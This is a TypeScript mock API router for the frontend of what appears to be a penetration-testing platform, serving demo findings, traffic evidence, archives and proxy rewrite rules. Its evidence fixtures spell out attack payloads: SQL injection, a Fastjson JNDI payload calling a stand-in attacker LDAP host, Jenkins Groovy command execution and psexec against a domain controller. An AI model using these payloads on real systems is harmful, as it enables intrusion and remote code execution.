// Mock 路由：把 (method, path) 映射到 lib/mock/data 的静态数据。
// 未命中的一律返回安全默认（[] / {} / {ok:true}），保证任何页面都不崩。
// 只在 NEXT_PUBLIC_MOCK=1 时经由 api.ts 的 http() 短路进入这里。

import {
  classifyCompanyScopeLine,
  companyScopeRuleError,
  isCompanyScopeKind,
  normalizeCompanyScopeValue,
} from "../company-scope";
import { computeFindingSLASummary, DEFAULT_FINDING_SLA_POLICY } from "../finding-sla";
import { formatRewriteMatchSummary, isSensitiveRewriteRule, sanitizeRewriteRuleFields } from "../rewrite-rules";
import { redactBody, redactUrl } from "../traffic-utils";
import type {
  Activity,
  ArchiveBatchItem,
  Asset,
  BatchControlItem,
  Company,
  CompanyScopeRule,
  Conversation,
  EvidenceBodyPreview,
  FindingAssignee,
  FindingNote,
  FindingRetest,
  FindingSLAPolicy,
  FindingTraffic,
  FindingTrafficBinding,
  IntentAsset,
  ModelPricing,
  ProxyRewriteRule,
  ScopeRow,
  Task,
  TaskArchive,
  TaskAssetMutation,
  TaskAssetScopeMutation,
  TaskCategory,
  TaskLLMResolution,
  TaskScopeRow,
  TaskTemplate,
  TrafficEvidenceRole,
  TrafficEvidenceSnapshot,
  TrafficFilterConfig,
  TrafficFilterPreset,
  TrafficFilterPresetVisibility,
} from "../types";
import * as D from "./data";

const delay = (ms = 120) => new Promise((r) => setTimeout(r, ms));

// Requests mutate a runtime copy, never the exported fixtures. This keeps module
// initialization deterministic for tests/HMR while preserving state across mock calls.
const mockInterceptHistory = structuredClone(D.interceptHistory);
const mockInterceptPending = structuredClone(D.interceptPending);
const mockInterceptDetails = structuredClone(D.interceptDetails);
const mockInterceptRules = D.interceptRules.map((r) => ({
  ...structuredClone(r),
  status: "active" as "active" | "revoked",
  revoked_at: undefined as string | undefined,
  revoked_by: undefined as string | undefined,
  revocation_reason: undefined as string | undefined,
}));
const mockAssetInterceptRules = [
  {
    id: 1,
    enabled: true,
    kind: "fuzzy_domain",
    pattern: ".gov",
    note: "内置：禁止对政府域名执行测试",
    builtin: true,
    status: "active" as "active" | "revoked",
    revoked_at: undefined as string | undefined,
    revoked_by: undefined as string | undefined,
    revocation_reason: undefined as string | undefined,
    created_at: "2026-04-01T00:00:00Z",
    updated_at: "2026-04-01T00:00:00Z",
  },
  {
    id: 2,
    enabled: true,
    kind: "fuzzy_domain",
    pattern: ".gov.cn",
    note: "内置：禁止对政府域名执行测试",
    builtin: true,
    status: "active" as "active" | "revoked",
    revoked_at: undefined as string | undefined,
    revoked_by: undefined as string | undefined,
    revocation_reason: undefined as string | undefined,
    created_at: "2026-04-01T00:00:00Z",
    updated_at: "2026-04-01T00:00:00Z",
  },
  {
    id: 3,
    enabled: true,
    kind: "fuzzy_domain",
    pattern: ".edu",
    note: "内置：禁止对教育域名执行测试",
    builtin: true,
    status: "active" as "active" | "revoked",
    revoked_at: undefined as string | undefined,
    revoked_by: undefined as string | undefined,
    revocation_reason: undefined as string | undefined,
    created_at: "2026-04-01T00:00:00Z",
    updated_at: "2026-04-01T00:00:00Z",
  },
  {
    id: 4,
    enabled: true,
    kind: "fuzzy_domain",
    pattern: ".edu.cn",
    note: "内置：禁止对教育域名执行测试",
    builtin: true,
    status: "active" as "active" | "revoked",
    revoked_at: undefined as string | undefined,
    revoked_by: undefined as string | undefined,
    revocation_reason: undefined as string | undefined,
    created_at: "2026-04-01T00:00:00Z",
    updated_at: "2026-04-01T00:00:00Z",
  },
  {
    id: 5,
    enabled: false,
    kind: "cidr",
    pattern: "10.250.0.0/16",
    note: "旧隔离网段（已撤销示例）",
    builtin: false,
    status: "revoked" as "active" | "revoked",
    revoked_at: "2026-04-12T08:15:00Z",
    revoked_by: "sec.admin@corp.internal",
    revocation_reason: "网段已迁出生产边界，改由新 CIDR 规则覆盖",
    created_at: "2026-04-02T00:00:00Z",
    updated_at: "2026-04-12T08:15:00Z",
  },
];
const mockGovernanceAuditEvents: Array<{
  id: number;
  event_id: string;
  resource_type: string;
  resource_id: string;
  action: string;
  actor: string;
  actor_role: string;
  decided_at: string;
  reason: string;
  before_snapshot: unknown;
  after_snapshot: unknown;
}> = [
  {
    id: 103,
    event_id: "evt-gov-20260412-03",
    resource_type: "asset_intercept_rule",
    resource_id: "5",
    action: "rule.revoked",
    actor: "sec.admin@corp.internal",
    actor_role: "security_admin",
    decided_at: "2026-04-12T08:15:00Z",
    reason: "网段已迁出生产边界，改由新 CIDR 规则覆盖",
    before_snapshot: { id: 5, kind: "cidr", pattern: "10.250.0.0/16", enabled: true, status: "active" },
    after_snapshot: {
      id: 5,
      kind: "cidr",
      pattern: "10.250.0.0/16",
      enabled: false,
      status: "revoked",
      revoked_by: "sec.admin@corp.internal",
      revocation_reason: "网段已迁出生产边界，改由新 CIDR 规则覆盖",
    },
  },
  {
    id: 102,
    event_id: "evt-gov-20260411-02",
    resource_type: "intercept_rule",
    resource_id: "1",
    action: "rule.updated",
    actor: "ARTEX",
    actor_role: "admin",
    decided_at: "2026-04-11T14:32:10Z",
    reason: "收紧高危破坏性命令拦截优先级至 100",
    before_snapshot: { id: 1, name: "禁止高危删除", priority: 50, action: "deny", enabled: true, status: "active" },
    after_snapshot: { id: 1, name: "禁止高危删除", priority: 100, action: "deny", enabled: true, status: "active" },
  },
  {
    id: 101,
    event_id: "evt-gov-20260410-01",
    resource_type: "settings",
    resource_id: "global",
    action: "config.updated",
    actor: "ARTEX",
    actor_role: "admin",
    decided_at: "2026-04-10T09:05:00Z",
    reason: "更新全局出站代理配置（凭据已脱敏）",
    before_snapshot: { global_proxy: "" },
    after_snapshot: { global_proxy: "http://[REDACTED]:[REDACTED]@proxy.corp.internal:8080" },
  },
];

const nowISO = new Date().toISOString();
const mockTrafficPresets: TrafficFilterPreset[] = [
  {
    id: 1,
    key: "hide_static",
    name: "隐藏静态资源",
    description: "隐藏图片、样式表、字体和音视频等静态资源",
    builtin: true,
    visibility: "shared",
    filters: { hide_static: true },
    created_at: nowISO,
    updated_at: nowISO,
  },
  {
    id: 2,
    key: "json_api",
    name: "JSON API 流量",
    description: "聚焦 JSON 接口响应并隐藏静态资源",
    builtin: true,
    visibility: "shared",
    filters: { hide_static: true, mime_types: ["json"] },
    created_at: nowISO,
    updated_at: nowISO,
  },
  {
    id: 3,
    name: "目标 API 排查",
    description: "范围内接口排查视图",
    builtin: false,
    owner: "usr-mock-admin",
    visibility: "private",
    filters: {
      in_scope: true,
      hide_static: true,
      mime_types: ["json", "html"],
      exclude_hosts: ["cdn.acme.com"],
      exclude_status: ["304"],
    },
    created_at: nowISO,
    updated_at: nowISO,
  },
  {
    id: 4,
    name: "团队共享 API 视图",
    description: "其他操作员共享的接口排查预设",
    builtin: false,
    owner: "usr-mock-alice",
    visibility: "shared",
    filters: {
      hide_static: true,
      mime_types: ["json"],
      exclude_status: ["304"],
    },
    created_at: nowISO,
    updated_at: nowISO,
  },
];
let nextMockTrafficPresetId = 5;

function mockMatchesMime(contentType: string, token: string): boolean {
  const ct = (contentType || "").toLowerCase();
  const tok = token.trim().toLowerCase();
  switch (tok) {
    case "json":
      return ct.includes("json");
    case "html":
      return ct.startsWith("text/html") || ct.startsWith("application/xhtml");
    case "xml":
      return ct.includes("xml");
    case "script":
    case "js":
    case "javascript":
      return ct.includes("javascript") || ct.includes("ecmascript");
    case "css":
    case "stylesheet":
      return ct.startsWith("text/css");
    case "image":
    case "images":
      return ct.startsWith("image/");
    case "font":
    case "fonts":
      return ct.startsWith("font/") || ct.includes("font");
    case "media":
    case "audio":
    case "video":
      return ct.startsWith("audio/") || ct.startsWith("video/");
    case "text":
    case "plain":
      return ct.startsWith("text/plain");
    case "binary":
      return (
        ct.startsWith("application/octet-stream") ||
        ct.startsWith("application/pdf") ||
        ct.startsWith("application/zip") ||
        ct.startsWith("application/wasm")
      );
    default:
      return ct.includes(tok);
  }
}

function mockMatchesStatus(status: number, token: string): boolean {
  const s = token.trim().toLowerCase();
  if (/^[1-5]xx$/.test(s)) {
    const base = Number(s[0]) * 100;
    return status >= base && status < base + 100;
  }
  const exact = Number(s);
  return Number.isFinite(exact) && status === exact;
}
const mockTasks = structuredClone(D.tasks);
const mockFindings = structuredClone(D.findings);
let mockSLAPolicy: FindingSLAPolicy = { ...DEFAULT_FINDING_SLA_POLICY };
const mockAssignees: FindingAssignee[] = [
  { id: "u-sec-1", username: "linchen", display_name: "林晨", email: "linchen@acme.local", role: "operator" },
  { id: "u-sec-2", username: "wangyue", display_name: "王越", email: "wangyue@acme.local", role: "admin" },
  { id: "u-sec-3", username: "zhoumin", display_name: "周敏", email: "zhoumin@acme.local", role: "reviewer" },
];
let mockNextNoteId = 100;
const mockFindingNotes: Record<string, FindingNote[]> = {
  "f-1": [
    {
      id: 1,
      finding_id: 1,
      entry_type: "event",
      event_kind: "assignee_changed",
      body: "",
      metadata: { to_name: "林晨" },
      author_id: "u-sec-2",
      author_name: "王越",
      author_role: "admin",
      created_at: new Date(Date.now() - 3 * 24 * 60 * 60 * 1000).toISOString(),
    },
    {
      id: 2,
      finding_id: 1,
      entry_type: "note",
      body: "已在预发布环境复现，确认 `q` 参数直接拼接进入 MSSQL 查询语句。已同步研发排期，计划本周内切换为参数化查询并关闭详细报错回显。",
      author_id: "u-sec-1",
      author_name: "林晨",
      author_role: "operator",
      created_at: new Date(Date.now() - 18 * 60 * 60 * 1000).toISOString(),
    },
  ],
};
const mockNumericFindingId = (id: string) => Number(id.replace(/\D/g, "")) || 1;
const mockLLMRecords = structuredClone(D.llmRecords);
const mockTaskTemplates = structuredClone(D.taskTemplates);
const mockTaskCategories = structuredClone(D.taskCategories);
const mockConversations = structuredClone(D.conversations);
const mockRetests: FindingRetest[] = [];
const mockRetestMessages: Record<number, Activity[]> = {};
const mockSettings = structuredClone(D.settings);
let mockRewriteNextId = 100;
const mockGlobalRewriteRules: ProxyRewriteRule[] = [
  {
    id: 1,
    name: "Acme API Bearer 认证",
    priority: 10,
    enabled: true,
    scope_type: "exact_host",
    scope_pattern: "api.acme.com",
    methods: [],
    section: "request_header",
    action: "set",
    match_key: "Authorization",
    match_mode: "string",
    match_pattern: "",
    replace_value: "Bearer eyJhbGciOiJIUzI1NiJ9.mock-token-value",
    created_at: "2026-12-20T08:00:00Z",
    updated_at: "2026-12-20T08:00:00Z",
  },
  {
    id: 2,
    name: "Bug Bounty 标识头",
    priority: 20,
    enabled: true,
    scope_type: "wildcard_host",
    scope_pattern: "*.acme.com",
    methods: [],
    section: "request_header",
    action: "add",
    match_key: "X-Bug-Bounty",
    match_mode: "string",
    match_pattern: "",
    replace_value: "researcher-01",
    created_at: "2026-12-20T08:05:00Z",
    updated_at: "2026-12-20T08:05:00Z",
  },
  {
    id: 3,
    name: "Admin 会话 Cookie",
    priority: 30,
    enabled: false,
    scope_type: "exact_host",
    scope_pattern: "admin.acme.com",
    methods: [],
    section: "request_header",
    action: "set",
    match_key: "Cookie",
    match_mode: "string",
    match_pattern: "",
    replace_value: "sid=s3cr3t-admin-session-99",
    created_at: "2026-12-20T08:10:00Z",
    updated_at: "2026-12-20T08:10:00Z",
  },
  {
    id: 4,
    name: "移除响应 CSP 限制",
    priority: 40,
    enabled: true,
    scope_type: "exact_host",
    scope_pattern: "www.acme.com",
    methods: [],
    section: "response_header",
    action: "remove",
    match_key: "Content-Security-Policy",
    match_mode: "string",
    match_pattern: "",
    replace_value: "",
    created_at: "2026-12-20T08:15:00Z",
    updated_at: "2026-12-20T08:15:00Z",
  },
];
const mockTaskRewriteRules = new Map<number, ProxyRewriteRule[]>();
let mockModelPricing: ModelPricing[] = [
  {
    model: "claude-opus-4-8",
    input_per_million: 15,
    output_per_million: 75,
    cache_read_per_million: 1.5,
    cache_write_per_million: 18.75,
  },
];

// ── 关联流量证据(finding traffic) ─────────────────────────────────────────────
// 后端把请求/响应快照独立存到 evidence 表,前端详情页用 FindingTrafficPanel 展示。
// demo 里为部分漏洞预置绑定,快照直接引用 mock 抓包(data.traffic.exchanges),
// 其余漏洞返回空绑定。缺了这套路由,详情页会因读到空对象、访问 bindings.length 崩整页。
const mockExchangeById = new Map((D.traffic.exchanges ?? []).map((exchange) => [exchange.id, exchange]));

interface MockBindingSeed {
  traffic_id: string;
  role: TrafficEvidenceRole;
  note?: string;
}

// 每条漏洞预置的流量证据(finding id → 绑定的抓包)。选取与漏洞语义对应的请求,
// 让 demo 详情页的「关联流量」区块看起来真实。
const mockFindingTrafficSeeds: Record<string, MockBindingSeed[]> = {
  "f-1": [{ traffic_id: "x-2", role: "proof", note: "q 参数注入 payload，响应回显 MSSQL 报错。" }],
  "f-2": [
    { traffic_id: "x-8", role: "baseline", note: "本人订单 id=1001，作为正常对照。" },
    { traffic_id: "x-9", role: "proof", note: "改 id=1002 越权读到他人订单。" },
  ],
  "f-12": [
    { traffic_id: "x-15", role: "proof", note: "Fastjson @type JNDI payload，触发回连。" },
    { traffic_id: "x-16", role: "verification", note: "二次请求确认命令执行落地。" },
  ],
  "f-15": [
    { traffic_id: "x-17", role: "baseline", note: "Jenkins Script Console 未授权可达。" },
    { traffic_id: "x-18", role: "proof", note: "scriptText 执行 Groovy 命令返回 SYSTEM。" },
  ],
  "f-17": [{ traffic_id: "x-19", role: "proof", note: "psexec 以 svc_deploy 登录域控 DC01。" }],
};

// demo 用固定报文正文,避免详情页 Request/Response 空白。
const mockEvidenceBodies: Record<string, { req: string; resp: string }> = {
  "x-2": {
    req: "q=1' AND 1=CONVERT(int,@@version)--",
    resp: '{"error":"Conversion failed when converting the nvarchar value \'Microsoft SQL Server 2019 ...\' to data type int."}',
  },
  "x-8": { req: "", resp: '{"order_id":1001,"user_id":42,"amount":199.00}' },
  "x-9": {
    req: "",
    resp: '{"order_id":1002,"user_id":77,"amount":1299.00,"address":"北京市朝阳区 ****","phone":"138****6021"}',
  },
  "x-15": {
    req: '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}',
    resp: '{"status":"error","message":"internal server error"}',
  },
  "x-16": { req: '{"cmd":"id"}', resp: '{"status":"ok","out":"uid=33(www-data) gid=33(www-data)"}' },
  "x-17": { req: "", resp: "<html><title>Jenkins Script Console</title>..." },
  "x-18": { req: "script=println 'whoami'.execute().text", resp: "nt authority\\system" },
  "x-19": { req: "[psexec] acme/svc_deploy@10.10.10.10", resp: "[*] Got SYSTEM on DC01" },
};

// 运行期状态:finding id → 绑定列表(可增删改序,demo 内存态)。首次访问按种子初始化。
const mockFindingTraffic: Record<string, FindingTrafficBinding[]> = {};
const mockFindingTrafficVersion: Record<string, number> = {};
let mockBindingSeq = 900;

function mockBuildSnapshot(trafficId: string): TrafficEvidenceSnapshot {
  const exchange = mockExchangeById.get(trafficId);
  const capturedAt = exchange ? Math.floor(Date.parse(exchange.ts) / 1000) : 0;
  let pathAndQuery = "/";
  try {
    if (exchange) pathAndQuery = new URL(exchange.url).pathname + new URL(exchange.url).search;
  } catch {
    // 保底用根路径。
  }
  const body = mockEvidenceBodies[trafficId];
  return {
    id: `snap-${trafficId}`,
    source_traffic_id: trafficId,
    captured_at: capturedAt,
    url: exchange?.url ?? "",
    method: exchange?.method ?? "GET",
    status: exchange?.status ?? 0,
    content_type: exchange?.content_type ?? "",
    req_head: `${exchange?.method ?? "GET"} ${pathAndQuery} HTTP/1.1\nHost: ${exchange?.host ?? ""}`,
    resp_head: `HTTP/1.1 ${exchange?.status ?? 0}\nContent-Type: ${exchange?.content_type ?? ""}`,
    req_hash: `req-${trafficId}`,
    resp_hash: `resp-${trafficId}`,
    req_len: body ? new TextEncoder().encode(body.req).length : 0,
    resp_len: exchange?.resp_len ?? (body ? new TextEncoder().encode(body.resp).length : 0),
  };
}

function mockTrafficBindings(findingID: string): FindingTrafficBinding[] {
  if (!mockFindingTraffic[findingID]) {
    const seeds = mockFindingTrafficSeeds[findingID] ?? [];
    mockFindingTraffic[findingID] = seeds.map((seed, index) => ({
      id: String(++mockBindingSeq),
      finding_id: findingID,
      snapshot_id: `snap-${seed.traffic_id}`,
      role: seed.role,
      note: seed.note ?? "",
      position: index,
      created_at: new Date(Date.now() - (seeds.length - index) * 1000).toISOString(),
      snapshot: mockBuildSnapshot(seed.traffic_id),
    }));
    mockFindingTrafficVersion[findingID] = 1;
  }
  return mockFindingTraffic[findingID];
}

function mockTrafficSummary(findingID: string): FindingTraffic {
  const bindings = mockTrafficBindings(findingID).map((binding, index) => ({
    ...binding,
    position: index,
    // 列表/摘要接口剥掉报文头,与后端 trafficSummary 一致。
    snapshot: { ...binding.snapshot, req_head: "", resp_head: "" },
  }));
  const version = mockFindingTrafficVersion[findingID] ?? 1;
  return { finding_id: findingID, version, report_version: version, bindings };
}

function mockTrafficCount(findingID: string): number {
  return mockTrafficBindings(findingID).length;
}

function mockEvidencePreview(text: string): EvidenceBodyPreview {
  return { content: text, offset: 0, total: text.length, next_offset: text.length, truncated: false, binary: false };
}

function advanceMockRetests() {
  for (const retest of mockRetests) {
    if (retest.status !== "running" || retest.conversation_id == null) continue;
    if (Date.now() - Date.parse(retest.created_at) < 15000) continue;
    retest.status = "completed";
    retest.verdict = "inconclusive";
    retest.summary = "演示环境未执行真实验证，无法确认漏洞当前状态。";
    retest.evidence =
      "### 演示记录\n\n已关联原漏洞。此环境未连接真实 Agent，也未向目标发送请求；请在实际部署中执行复测。";
    retest.finished_at = new Date().toISOString();
    mockRetestMessages[retest.conversation_id].push({
      seq: 3,
      worker: "retester",
      ts: retest.finished_at,
      kind: "text",
      summary: retest.summary,
      detail: retest.evidence,
    });
  }
}

function stopMockRetest(conversationID: number) {
  for (const retest of mockRetests) {
    if (retest.conversation_id !== conversationID || !["pending", "running"].includes(retest.status)) continue;
    retest.status = "stopped";
    retest.finished_at = new Date().toISOString();
    retest.error = "演示复测已停止";
  }
}
const mockIntents = structuredClone(D.intents);
const mockCompanies = structuredClone(D.companies);
const mockAssets = structuredClone(D.assets);
const mockActivity = structuredClone(D.activity);
type MockTaskArchiveSnapshot = {
  task: Task;
  numericTaskID: number;
  assetIDs: number[];
  assetSources: Array<[number, MockTaskAssetSource]>;
};
type MockTaskArchive = TaskArchive & { snapshot: MockTaskArchiveSnapshot };
const mockTaskArchives: MockTaskArchive[] = [];
let nextMockTaskArchiveID = 1;
const mockTaskAssetIDs = new Map(D.tasks.map((task, index) => [task.id, index + 1]));
const mockTaskScopes = new Map<string, TaskScopeRow[]>();
type MockTaskAssetSource = Pick<Asset, "task_source" | "task_source_summary" | "task_source_node_id">;
const mockTaskAssetSources = new Map<string, MockTaskAssetSource>();
let nextMockTaskAssetID = D.tasks.length + 1;
let mockActiveTask = D.ACTIVE_TASK;

function mockTaskAssetSourceKey(taskID: string, assetID: number): string {
  return JSON.stringify([taskID, assetID]);
}

function publicMockTaskArchive(archive: MockTaskArchive): TaskArchive {
  const { snapshot: _snapshot, ...item } = archive;
  return structuredClone(item);
}

function mockArchiveTaskID(taskID: string): number {
  const numeric = Number(taskID);
  if (Number.isSafeInteger(numeric) && numeric > 0) return numeric;
  return mockTaskAssetID(taskID) ?? 0;
}

function mockTaskArchiveBlocker(taskID: string): string | undefined {
  return mockTasks.find(
    (candidate) =>
      candidate.id !== taskID &&
      (candidate.source_task_ids ?? []).map(String).includes(taskID) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  )?.id;
}

function publicMockTask(task: Task): Task {
  const item = structuredClone(task);
  const blocker = mockTaskArchiveBlocker(task.id);
  if (blocker) item.archive_blocked_by_task_id = blocker;
  else delete item.archive_blocked_by_task_id;
  return item;
}

function mockArchiveTask(taskID: string): MockTaskArchive {
  const task = mockTasks.find((item) => item.id === taskID);
  if (!task) throw new Error("任务不存在");
  if (!["paused", "done", "failed", "timeout"].includes(task.status) && !task.paused) {
    throw new Error(task.queued ? "排队中的任务必须先暂停" : "运行中的任务必须先暂停");
  }
  const existing = mockTaskArchives.find((item) => item.task_id === mockArchiveTaskID(taskID));
  if (existing) throw new Error("任务已经在归档队列中");
  const dependent = mockTasks.find(
    (candidate) =>
      candidate.id !== taskID &&
      (candidate.source_task_ids ?? []).map(String).includes(taskID) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  );
  if (dependent) throw new Error(`任务被未归档任务 #${dependent.id} 直接继承，暂不能归档`);

  const numericTaskID = mockArchiveTaskID(taskID);
  const assetIDs = mockAssets.filter((asset) => asset.task_ids.includes(numericTaskID)).map((asset) => asset.id);
  const assetSources: Array<[number, MockTaskAssetSource]> = [];
  for (const assetID of assetIDs) {
    const source = mockTaskAssetSources.get(mockTaskAssetSourceKey(taskID, assetID));
    if (source) assetSources.push([assetID, structuredClone(source)]);
  }
  const findings = mockFindings.filter((finding) => finding.task_id === taskID);
  const llmRecords = mockLLMRecords.filter((record) => record.task_id === taskID);
  const tokens = task.tokens ?? { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 };
  const now = new Date().toISOString();
  const archive: MockTaskArchive = {
    id: nextMockTaskArchiveID++,
    task_id: numericTaskID,
    state: "archive_queued",
    phase: "等待归档",
    progress: 0,
    format_version: 1,
    original_size: 0,
    compressed_size: 0,
    task_name: task.name ?? "",
    task_description: task.description,
    task_goal: task.goal,
    original_status: task.status,
    category_id: task.category_id,
    category_name: task.category_name,
    source_task_ids: (task.source_task_ids ?? []).map(mockArchiveTaskID).filter((id) => id > 0),
    remaining_timeout_seconds: 0,
    data_counts: {
      assets: assetIDs.length,
      findings: findings.length,
      llm_records: llmRecords.length,
    },
    aggregate_stats: {
      tokens: {
        calls: llmRecords.length,
        input_tokens: tokens.input_tokens,
        output_tokens: tokens.output_tokens,
        cache_read_tokens: tokens.cache_read_tokens,
        cache_write_tokens: tokens.cache_write_tokens,
      },
      findings: findings.reduce<Record<string, number>>((counts, finding) => {
        counts[finding.severity] = (counts[finding.severity] ?? 0) + 1;
        return counts;
      }, {}),
    },
    requested_at: now,
    created_at: now,
    updated_at: now,
    snapshot: { task: structuredClone(task), numericTaskID, assetIDs, assetSources },
  };
  mockTaskArchives.unshift(archive);
  setTimeout(() => {
    if (archive.state !== "archive_queued") return;
    archive.state = "archiving";
    archive.phase = "压缩任务数据";
    archive.progress = 55;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "archiving" && archive.state !== "archive_queued") return;
    archive.state = "ready";
    archive.phase = "归档完成";
    archive.progress = 100;
    archive.archived_at = new Date().toISOString();
    archive.updated_at = archive.archived_at;
    archive.original_size = Math.max(4096, JSON.stringify(archive.snapshot).length * 4);
    archive.compressed_size = Math.max(1024, Math.round(archive.original_size * 0.32));
    const index = mockTasks.findIndex((item) => item.id === taskID);
    if (index >= 0) mockTasks.splice(index, 1);
    for (const asset of mockAssets) asset.task_ids = asset.task_ids.filter((id) => id !== numericTaskID);
    deleteMockTaskAssetSources(taskID);
    if (mockActiveTask === taskID) {
      mockActiveTask = mockTasks[0]?.id ?? "";
      for (const item of mockTasks) item.active = item.id === mockActiveTask;
    }
  }, 500);
  return archive;
}

function mockRestoreArchive(archive: MockTaskArchive): void {
  if (archive.state !== "ready" && archive.state !== "restore_failed") throw new Error("当前归档状态不可还原");
  archive.state = "restore_queued";
  archive.phase = "等待还原";
  archive.progress = 0;
  archive.error = undefined;
  archive.updated_at = new Date().toISOString();
  setTimeout(() => {
    if (archive.state !== "restore_queued") return;
    archive.state = "restoring";
    archive.phase = "恢复任务数据";
    archive.progress = 60;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "restoring" && archive.state !== "restore_queued") return;
    const restored = structuredClone(archive.snapshot.task);
    restored.active = false;
    restored.queued = false;
    if (!mockTasks.some((task) => task.id === restored.id)) mockTasks.push(restored);
    mockTaskAssetIDs.set(restored.id, archive.snapshot.numericTaskID);
    for (const assetID of archive.snapshot.assetIDs) {
      const asset = mockAssets.find((candidate) => candidate.id === assetID);
      if (asset && !asset.task_ids.includes(archive.snapshot.numericTaskID)) {
        asset.task_ids.push(archive.snapshot.numericTaskID);
      }
    }
    for (const [assetID, source] of archive.snapshot.assetSources) setMockTaskAssetSource(restored.id, assetID, source);
    const index = mockTaskArchives.indexOf(archive);
    if (index >= 0) mockTaskArchives.splice(index, 1);
    sortMockTasks();
  }, 500);
}

function mockDeleteArchive(archive: MockTaskArchive): void {
  if (archive.state !== "ready" && archive.state !== "delete_failed") throw new Error("当前归档状态不可永久删除");
  const dependent = mockTaskArchives.find(
    (candidate) => candidate.id !== archive.id && candidate.source_task_ids.includes(archive.task_id),
  );
  if (dependent) throw new Error(`归档仍被任务 #${dependent.task_id} 依赖，无法永久删除`);
  archive.state = "delete_queued";
  archive.phase = "等待永久删除";
  archive.progress = 0;
  archive.error = undefined;
  archive.updated_at = new Date().toISOString();
  setTimeout(() => {
    if (archive.state !== "delete_queued") return;
    archive.state = "deleting";
    archive.phase = "删除归档包";
    archive.progress = 70;
  }, 100);
  setTimeout(() => {
    const index = mockTaskArchives.indexOf(archive);
    if (index >= 0) mockTaskArchives.splice(index, 1);
  }, 450);
}

function setMockTaskAssetSource(taskID: string, assetID: number, source: MockTaskAssetSource) {
  mockTaskAssetSources.set(mockTaskAssetSourceKey(taskID, assetID), source);
}

function mockAssetForTask(taskID: string, asset: Asset): Asset {
  const source = mockTaskAssetSources.get(mockTaskAssetSourceKey(taskID, asset.id));
  return source ? { ...asset, ...source } : asset;
}

function deleteMockTaskAssetSources(taskID: string, assetID?: number) {
  if (assetID !== undefined) {
    mockTaskAssetSources.delete(mockTaskAssetSourceKey(taskID, assetID));
    return;
  }
  for (const key of mockTaskAssetSources.keys()) {
    const [linkedTaskID] = JSON.parse(key) as [string, number];
    if (linkedTaskID === taskID) mockTaskAssetSources.delete(key);
  }
}

function mockTaskAssetID(taskID: string): number | undefined {
  const numeric = Number(taskID);
  if (Number.isInteger(numeric) && numeric > 0) return numeric;
  return mockTaskAssetIDs.get(taskID);
}

function mockAssetCounts(taskID?: string | null): Record<string, number> {
  const numericTaskID = taskID ? mockTaskAssetID(taskID) : undefined;
  return mockAssets.reduce<Record<string, number>>((counts, asset) => {
    if (taskID && (numericTaskID === undefined || !asset.task_ids.includes(numericTaskID))) return counts;
    counts[asset.type] = (counts[asset.type] ?? 0) + 1;
    return counts;
  }, {});
}

function mockAssetMatchesDSL(asset: Asset, dsl: string): boolean {
  const query = dsl
    .replaceAll(/[()"]/g, " ")
    .replaceAll(/\b(?:AND|OR)\b/gi, " ")
    .replaceAll(/\b[a-z_][a-z0-9_]*(?:==|!=|>=|<=|=|>|<)/gi, " ")
    .trim()
    .toLowerCase();
  if (!query) return true;
  const haystack = JSON.stringify(asset).toLowerCase();
  return query.split(/\s+/).every((term) => haystack.includes(term));
}

// mockFilterFindings 应用发现页的公共筛选(严重度/状态/类型/任务/关键词),资产
// 子树筛选另走 mockApplyAssetScope —— 与后端 FindingFilter.where() 的分工一致。
function mockFilterFindings(q: URLSearchParams): (typeof mockFindings)[number][] {
  let list = mockFindings.filter((finding) => mockFindingMatchesQuery(finding, q.get("q")));
  const severity = q.get("severity");
  const status = q.get("status");
  const vulnclass = q.get("vulnclass");
  const taskID = q.get("task_id");
  const assigneeID = q.get("assignee_id");
  const slaState = q.get("sla_state");
  if (severity) list = list.filter((finding) => finding.severity === severity);
  if (status) list = list.filter((finding) => finding.status === status);
  if (vulnclass) list = list.filter((finding) => finding.vulnclass === vulnclass);
  if (taskID === "__unassigned__") list = list.filter((finding) => !finding.task_id);
  else if (taskID) list = list.filter((finding) => finding.task_id === taskID);
  if (assigneeID === "__unassigned__") list = list.filter((finding) => !finding.assignee_id);
  else if (assigneeID) list = list.filter((finding) => finding.assignee_id === assigneeID);
  if (slaState) {
    list = list.filter((finding) => computeFindingSLASummary(finding.status, finding.sla_due_at).state === slaState);
  }
  return list;
}

function mockFindingMatchesQuery(finding: (typeof mockFindings)[number], query: string | null): boolean {
  const needle = query?.trim().toLowerCase();
  if (!needle) return true;
  return [finding.name, finding.vulnclass, finding.summary, finding.evidence, finding.report].some((value) =>
    String(value ?? "")
      .toLowerCase()
      .includes(needle),
  );
}

// ── 「按资产」视图 ────────────────────────────────────────────────────────────
// 后端把树建在 db/finding_assets.go 里(只收有发现的资产 + 逐层补齐祖先,计数沿
// 祖先链去重累加)。这里用同一套父子优先级在内存里重放一遍,让 demo 模式的层级、
// 计数、子树筛选与真后端保持一致。

const UNASSIGNED_ASSET = "__none__";

function mockAssetLabel(asset: (typeof mockAssets)[number]): string {
  // 没有 URL 的服务补端口,否则标签会和宿主 IP/域名那行完全一样(与后端一致)。
  if (asset.type === "service" && !asset.url) {
    const host = asset.domain || asset.ip;
    if (host && asset.port) return `${host}:${asset.port}`;
  }
  return asset.url || asset.domain || asset.ip || asset.app_name || `#${asset.id}`;
}

// mockAssetHost 与后端 hostPortOf 一致:优先 domain,其次 URL 里的 host,最后 ip。
function mockAssetHost(asset: (typeof mockAssets)[number]): { host: string; port: number } {
  let host = asset.domain ?? "";
  let port = asset.port ?? 0;
  if (!host && asset.url) {
    try {
      const url = new URL(asset.url);
      host = url.hostname.replace(/^\[|\]$/g, "");
      if (!port) port = Number(url.port) || (url.protocol === "https:" ? 443 : 80);
    } catch {
      // 非法 URL 就退回 ip。
    }
  }
  if (!host) host = asset.ip ?? "";
  return { host, port };
}

interface MockAssetTreeNode {
  key: string;
  parent?: string;
  kind: string;
  label: string;
  asset_id?: number;
  company_id?: number;
  self: number;
  total: number;
  critical: number;
  high: number;
  medium: number;
  low: number;
  last_found_at: string;
}

